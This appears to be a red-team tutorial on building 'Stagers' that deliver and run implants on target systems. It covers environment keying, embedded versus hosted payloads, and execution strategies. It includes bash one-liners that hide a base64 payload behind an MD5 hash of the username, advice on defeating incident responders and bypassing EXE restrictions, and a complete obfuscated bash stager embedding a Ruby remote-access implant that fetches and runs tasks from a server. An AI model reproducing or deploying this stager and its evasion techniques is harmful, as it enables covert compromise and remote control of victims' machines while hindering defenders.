## Stager Design
Stagers are files or CLI "one-liners" that are used to execute an Implant. Like Implants, Stagers need to include an exection strategy, and should include some level of environment keying. Unlike Implants, Stagers do not need to maintain ongoing communication with a Station/C2, and therefore, we do not need to worry about implementing Channel or Cryptography in our Stagers. In this way, you can think of Stagers like a very bare bones, single instruction Implant. 

NOTE: You don't always need to use a Stager! If you can get your Implant on the system and kick off execution without a Stager, then staging is an unneeded step.

Stagers are useful in a couple of scenarios:

- Initial execution is limited, either in complexity, or payload size.
- The target system only allows execution of a limited set of file types.

For example, if we have sysadmin credentials on a MsSQL instance, we can execute arbitrary OS commands with xp_dritree, but we will likely want to run more complex instructions, like performing a Potato type attack for privilege escalation. To do that, we can create a HTA or PS1 stager that we can load and execute with simple one-liners and stage a more feature rich Implant.

In our second scenario, we may find that our target systems are hardened against running arbitrary .EXE files. In this case, we can often use an approved file type (.HTA, .ISO, .JS, .VBA, .VBS, etc.) to execute Implants that would normally have an EXE extention. For example, using a JSCript Stager to load a C# .EXE Implant through techniques like [DotNetToJScript](https://github.com/tyranid/DotNetToJScript).

To write effective and modular Stagers, it is useful to abtract the three key components of a Stager: Keying, Payload, and Execution Strategy.

### Keying
Like Implants, it's always a good idea to include a kill switch to stop the Stager from successfully running on a non-target device. The data we key off of and the keying strategy are only limited by creativity of the operator.

Building off our example from Keying Implants, we can apply a very similar strategy to key a bash stager based on the current user:

`echo ZWNobye598eb4AncHV0cyAiSGVsbG8gZnJvbSBSdWJ5ISInIHwgcnVieQ== | sed 's/'$(whoami | openssl md5 | cut -c1-7)'//' | base64 --decode | bash`

The above one-liner executes a Ruby script only when it is running as 'target_user'. To prove it, we can short circuit the Stager like so:

`echo ZWNobye598eb4AncHV0cyAiSGVsbG8gZnJvbSBSdWJ5ISInIHwgcnVieQ== | sed 's/'$(echo target_user | openssl md5 | cut -c1-7)'//' | base64 --decode | bash`

Generating this payload is quite simple:

- Base64 our payload such that it can be piped to bash once it is decoded.
- Calculate the first 7 digits of the MD5 hash of the target username. That should be sufficient to ensure those exact digits will not randomly occur in our Base64 from step 1.
- Stick those 7 digits somewhere inside our Base64 string. Closer to the begining is better, to break decoding earlier and obfuscate more of the actually payload. Though, right at the begining is too obvious.
- Pipe our modified payload through a sed command to remove the 7 digits based on the current user.
- Pipe to Base64 decode and then bash!

In essence, we just use a combo of 'whoami', 'openssl', and 'sed' to throw a wrench in our payload when run by the wrong user. 

While a savvy blueteamer may notice that they can remove 7 characters at an incrementing offset from the beggining of the payload data until they get the right 7, this is still a serious pain to have to script or do by hand.

- What if we include additional portions of the MD5 hash at different offsets? 
- What if we nest it like a Russian Doll? 

You can imagine it is easy for us to script in multiple roadblocks like this with little additional effort on our end. Keep in mind that the goal here is to apply a little creativity to stop execution on the wrong systems and protect our precious Implants.

## Payload
A Stager's Payload is the Implant that it will attempt to stage. When designing a Stager, we have two options when it comes to payload delivery:

- Embedded Payloads: The full Implant is included with the Stager code.
- Hosted Payloads: The Stager retrieves the Payload from a network resource.

There are a few Pros and Cons to keep in mind when selecting a strategy:

|   | Embedded | Hosted |
| ----- | ----- | ----- |
| Potential Network Detection | Non Issue | IR May Detect Staging |
| Potential Network Block/Failure | Non Issue | Proxy May Block Staging |
| Code Exposure | Full Payload May be Recovered | Operator Can Stop Hosting |
| Stager Size | Larger | Smaller |
| Late Detonation | Possible | Operator Can Stop Hosting |

Hosting our Payloads makes our Stagers as small as possible and allows us to stop hosting the Payload at any time to prevent late detonation or inspection if Incident Response is able to reverse engineer our Keying strategy. However, it comes with a major downside of adding an additional failure point to the staging process. We may achieve code execution on the target host, but if the Stager cannot access its hosted Payload, because it is blocked or some other network failure, then we will never get our foothold.

When staging from hosted Payloads, it is best to implement two Keying strategies. One to hide the source of the Payload, and one to decrypt the Payload itself.

When staging embedded Payloads, it is best to also include some kind of time-based kill switch in the Stager to prevent detonation after the designated attack window.

## Execution
The execution strategy you choose for a Stager will be largely dependent on the format of the Payload. Like Implants, we can design Stagers to execute Payloads as compiled code, intermediate code, or script code. To get some quick options, it is often as easy as Googling "run {payload format} from {stager language}".


Example Bash Stager for Ruby Implant:
```bash
echo ZWNobyBe598eb4jbVZ4ZFdseVpTQW5aR2xuWlhOMEp3cHlaWEYxYVhKbElDZGlZWE5sTmpRbkNuSmxjWFZwY21VZ0ozVnlhU2NLY21WeGRXbHlaU0FuYm1WMEwyaDBkSEFuQ21SbFppQmxiblpyWlhrb0tRb2dJSFZ6WlhJZ1BTQW5kR0Z5WjJWMFgzVnpaWEluQ2lBZ2JXUTFJRDBnUkdsblpYTjBPanBOUkRVdWJtVjNDaUFnYldRMUxuVndaR0YwWlNCMWMyVnlDaUFnYVdZZ2JXUTFMbWhsZUdScFoyVnpkQ0E5UFNBbk5qRTVNemt3T1RVek1ETmpaR1E1TjJNeVlUY3haR0l4T1RaaE56aGhNakVuQ2lBZ0lDQnlaWFIxY200Z1FtRnpaVFkwTG1SbFkyOWtaVFkwS0NKaFNGSXdZMFJ2ZGt3eWVIWlpNa1p6WVVjNWVtUkVielJOUkdkM0lpa0tJQ0JsYkhObENpQWdJQ0JsZUdsMENpQWdaVzVrQ21WdVpBcGpiR0Z6Y3lCRGNubHdkRzhLSUNCa1pXWWdaVzVqS0dSaGRHRXBDaUFnSUNCQ1lYTmxOalF1Wlc1amIyUmxOalFvWkdGMFlTa0tJQ0JsYm1RS0lDQmtaV1lnWkdWaktHUmhkR0VwQ2lBZ0lDQkNZWE5sTmpRdVpHVmpiMlJsTmpRb1pHRjBZU2tLSUNCbGJtUUtaVzVrQ21Oc1lYTnpJRU5vWVc1dVpXd0tJQ0J5WlhGMWFYSmxJQ2R6YjJOclpYUW5DaUFnWkdWbUlHbHVhWFJwWVd4cGVtVW9LUW9nSUNBZ1FITmxjblpsY2lBOUlHVnVkbXRsZVNncENpQWdJQ0JBWTNKNWNIUnZJRDBnUTNKNWNIUnZMbTVsZHdvZ0lDQWdhVzF3WDJsa0lEMGdKMmx0Y0d4aGJuUXhKd29nSUNBZ2RYTmxjaUE5SUVWT1Zsc2lWVk5GVWlKZENpQWdJQ0JqYjIxd0lEMGdVMjlqYTJWMExtZGxkR2h2YzNSdVlXMWxDaUFnSUNCa2IyMGdQU0JUYjJOclpYUXVaMlYwYUc5emRHNWhiV1VLSUNBZ0lISmhibVFnUFNBb01DNHVMalVwTG0xaGNIc29PVGNySUhKaGJtUW9NallwS1M1amFISjlMbXB2YVc0S0lDQWdJRUJ5WVhSZmFXUWdQU0JDWVhObE5qUXVaVzVqYjJSbE5qUW9JaU43Y21GdVpIMDZJM3RwYlhCZmFXUjlPaU43ZFhObGNuMDZJM3RqYjIxd2ZUb2plMlJ2YlgwaUtRb2dJR1Z1WkFvZ0lHUmxaaUJuWlhSZmRHRnpheWdwQ2lBZ0lDQm5aWFJmZEdGemF5QTlJRlZTU1NnaUkzdEFjMlZ5ZG1WeWZTOC9hV1E5STN0QWNtRjBYMmxrZlNJcENpQWdJQ0JsYm1OZmRHRnpheUE5SUU1bGREbzZTRlJVVUM1blpYUmZjbVZ6Y0c5dWMyVW9aMlYwWDNSaGMyc3BDaUFnSUNCQVkzSjVjSFJ2TG1SbFl5aGxibU5mZEdGemF5NWliMlI1S1FvZ0lHVnVaQW9nSUdSbFppQjBZWE5yWDJsdktHUmhkR0VwQ2lBZ0lDQmxibU5mYjNWMGNIVjBJRDBnUUdOeWVYQjBieTVsYm1Nb1pHRjBZU2tLSUNBZ0lIQnZjM1JmYjNWMGNIVjBJRDBnVlZKSktDSWplMEJ6WlhKMlpYSjlMeUlwQ2lBZ0lDQndiM04wWDNKbGMzQnZibk5sSUQwZ1RtVjBPanBJVkZSUUxuQnZjM1FvY0c5emRGOXZkWFJ3ZFhRc0lHVnVZMTl2ZFhSd2RYUXBDaUFnSUNCd2IzTjBYM0psYzNCdmJuTmxMbUp2WkhrS0lDQmxibVFLWlc1a0NrQnBiblJsY25aaGJDQTlJRFVLUUdOb1lXNXVaV3dnUFNCRGFHRnVibVZzTG01bGR5Z3BDbmRvYVd4bElIUnlkV1VLSUNCMFlYTnJJRDBnUUdOb1lXNXVaV3d1WjJWMFgzUmhjMnNvS1FvZ0lHbG1JQ2gwWVhOcklDRTlJQ2NuS1NCMGFHVnVDaUFnSUNCMFlYTnJYMmxrSUQwZ2RHRnpheTV6Y0d4cGRDZ25PaWNwV3pCZENpQWdJQ0IwWVhOcklEMGdkR0Z6YXk1emNHeHBkQ2duT2ljcFd6RmRDaUFnSUNCcFppQjBZWE5ySUQwOUlDZGFXR2h3WkVFOVBTY2dkR2hsYmdvZ0lDQWdJQ0JBWTJoaGJtNWxiQzUwWVhOclgybHZLQ0lqZTNSaGMydGZhV1I5T2lON1FtRnpaVFkwTG1WdVkyOWtaVFkwS0NkRmVHbDBhVzVuSnlsOUlpa2dDaUFnSUNBZ0lHSnlaV0ZyQ2lBZ0lDQmxibVFLSUNBZ0lHOTFkSEIxZENBOUlHQWplMEpoYzJVMk5DNWtaV052WkdVMk5DaDBZWE5yS1gxZ0xuUnZYM011YzNSeWFYQWhDaUFnSUNCQVkyaGhibTVsYkM1MFlYTnJYMmx2S0NJamUzUmhjMnRmYVdSOU9pTjdRbUZ6WlRZMExtVnVZMjlrWlRZMEtHOTFkSEIxZENsOUlpa2dDaUFnWlc1a0NpQWdjMnhsWlhBZ1FHbHVkR1Z5ZG1Gc0NtVnVaQW89IHwgYmFzZTY0IC0tZGVjb2RlIHwgcnVieQo= | sed 's/'$(whoami | openssl md5 | cut -c1-7)'//' | base64 --decode | bash &
```

In this example, our keying strategy is to use a substitution based on the MD5 hash of the current user, our payload is embedded as a Base64 encoded blob, and our execution strategy is to pipe a script block into bash. With these three elements, we are able to stage our rat from a .SH file, while obscuring the Implant code, and even the Implant language.